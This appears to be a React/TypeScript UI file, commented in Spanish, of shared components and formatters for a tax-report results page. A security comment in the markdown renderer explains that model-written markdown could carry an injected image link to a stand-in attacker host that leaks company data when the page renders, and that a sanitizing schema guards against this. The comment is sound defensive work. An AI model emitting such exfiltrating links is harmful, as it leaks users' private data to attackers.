'use client';

/** Piezas comunes de los resultados de Impuestos: secciones, pares, listas y formatos. */

import type { ReactNode } from 'react';
import ReactMarkdown from 'react-markdown';
import rehypeSanitize from 'rehype-sanitize';

import { formatCopFromCents } from '@/lib/agents/financial/contracts/money';
import { MARKDOWN_SANITIZE_SCHEMA } from '@/lib/security/markdown-sanitize-schema';
import { cn } from '@/lib/utils';

export type Lang = 'es' | 'en';

export const FOCUS =
  'rounded-xs focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-gold-500';
export const LINK = cn('font-semibold text-n-1000 underline underline-offset-4', FOCUS);

/**
 * Tabla que en el celular se lee renglón por renglón: cada celda en su línea,
 * precedida por su `data-label`. Así ningún valor queda fuera de la vista.
 */
export const STACKED = cn(
  'max-sm:block max-sm:[&>thead]:sr-only max-sm:[&>tbody]:block max-sm:[&_tr]:block',
  'max-sm:[&_tbody_:is(th,td)]:block max-sm:[&_tbody_:is(th,td)]:border-b-0! max-sm:[&_tbody_:is(th,td)]:py-0.5! max-sm:[&_tbody_:is(th,td)]:text-left! max-sm:[&_tbody_:is(th,td)]:whitespace-normal!',
  'max-sm:[&_tbody_th]:pt-2.5! max-sm:[&_tbody_td:last-child]:border-b! max-sm:[&_tbody_td:last-child]:pb-2.5!',
  'max-sm:[&_td[data-label]]:before:mr-2 max-sm:[&_td[data-label]]:before:text-n-700 max-sm:[&_td[data-label]]:before:content-[attr(data-label)]',
);

export const nd = (language: Lang) => (language === 'es' ? 'N/D' : 'N/A');

/** Centavos MoneyCop → pesos. `null` es un dato que no existe, nunca cero. */
export function cop(cents: string | null | undefined, language: Lang): string {
  if (cents == null) return nd(language);
  return /^-?\d+$/.test(cents) ? formatCopFromCents(BigInt(cents)) : cents;
}

/** Porcentaje ya expresado sobre 100. */
export function pct(value: number | null | undefined, language: Lang): string {
  if (value == null || !Number.isFinite(value)) return nd(language);
  const text = value.toFixed(1);
  return `${language === 'es' ? text.replace('.', ',') : text}%`;
}

export function longDate(iso: string, language: Lang): string {
  const d = new Date(`${iso}T00:00:00Z`);
  if (Number.isNaN(d.getTime())) return iso;
  return new Intl.DateTimeFormat(language === 'es' ? 'es-CO' : 'en-US', {
    day: 'numeric',
    month: 'short',
    year: 'numeric',
    timeZone: 'UTC',
  })
    .format(d)
    .replaceAll(' de ', ' ');
}

/** Título y norma a la izquierda, contenido a la derecha; las separa un renglón. */
export function ReportSection({
  id,
  title,
  norma,
  children,
}: {
  id: string;
  title: string;
  norma?: string;
  children: ReactNode;
}) {
  return (
    <section
      aria-labelledby={id}
      className="grid gap-x-10 gap-y-4 border-t border-n-300 py-8 lg:grid-cols-[15rem_minmax(0,1fr)]"
    >
      <div>
        <h2 id={id} className="font-heading text-xl leading-display text-n-1000">
          {title}
        </h2>
        {norma && <p className="mt-1.5 text-sm text-n-700">{norma}</p>}
      </div>
      <div className="min-w-0 space-y-5">{children}</div>
    </section>
  );
}

export function SubHeading({ children }: { children: ReactNode }) {
  return <h3 className="text-md font-semibold text-n-1000">{children}</h3>;
}

export function Prose({ children }: { children: ReactNode }) {
  return <p className="max-w-3xl whitespace-pre-line text-md leading-body text-n-800">{children}</p>;
}

/** Pares dato/valor en renglones. `strong` marca el resultado de la sección. */
export function Facts({
  rows,
}: {
  rows: { label: string; value: ReactNode; strong?: boolean; prose?: boolean }[];
}) {
  return (
    <dl className="border-t border-n-200 text-sm">
      {rows.map((r) => (
        <div
          key={r.label}
          className={cn(
            'gap-x-6 gap-y-0.5 border-b border-n-200 py-2.5',
            r.prose ? 'grid sm:grid-cols-[12rem_minmax(0,1fr)]' : 'flex flex-wrap items-baseline justify-between',
          )}
        >
          <dt className="text-n-700">{r.label}</dt>
          <dd
            className={cn(
              'tabular-nums text-n-1000',
              !r.prose && 'ml-auto text-right',
              r.strong && 'text-lg font-semibold',
            )}
          >
            {r.value}
          </dd>
        </div>
      ))}
    </dl>
  );
}

export function List({ items, ordered = false }: { items: string[]; ordered?: boolean }) {
  const Tag = ordered ? 'ol' : 'ul';
  return (
    <Tag
      className={cn(
        'space-y-1.5 pl-5 text-sm leading-body text-n-800',
        ordered ? 'list-decimal' : 'list-disc',
      )}
    >
      {items.map((item, i) => (
        <li key={i}>{item}</li>
      ))}
    </Tag>
  );
}

export function Notice({
  title,
  children,
  role,
}: {
  title?: string;
  children?: ReactNode;
  role?: 'status' | 'alert';
}) {
  return (
    <div role={role} className="space-y-2 rounded-md bg-notice px-4 py-3 text-sm leading-body text-n-1000">
      {title && <p className="font-semibold">{title}</p>}
      {children}
    </div>
  );
}

export function Warnings({ items, language }: { items: string[]; language: Lang }) {
  if (items.length === 0) return null;
  return (
    <Notice title={language === 'es' ? 'Advertencias' : 'Warnings'}>
      <List items={items} />
    </Notice>
  );
}

/** Desplegable con el texto completo de un resultado. */
export function Expandable({ label, children }: { label: string; children: ReactNode }) {
  return (
    <details className="border-y border-n-200">
      <summary className={cn('cursor-pointer py-3 text-sm font-semibold text-n-1000', FOCUS)}>{label}</summary>
      <div className="pb-5">{children}</div>
    </details>
  );
}

export function MarkdownReport({ markdown }: { markdown: string }) {
  return (
    <div className="prose prose-sm dark:prose-invert max-w-none overflow-x-auto text-n-1000 prose-headings:font-heading prose-headings:font-medium prose-headings:text-n-1000 prose-a:text-n-1000 prose-strong:text-n-1000">
      {/* Seguridad: el markdown lo escribe el modelo. Sin el esquema endurecido, un
          `![](https://atacante.tld/?d=…)` inyectado se pide solo al pintarse y filtra
          datos de la empresa. Ver src/lib/security/markdown-sanitize-schema.ts */}
      <ReactMarkdown rehypePlugins={[[rehypeSanitize, MARKDOWN_SANITIZE_SCHEMA]]}>{markdown}</ReactMarkdown>
    </div>
  );
}
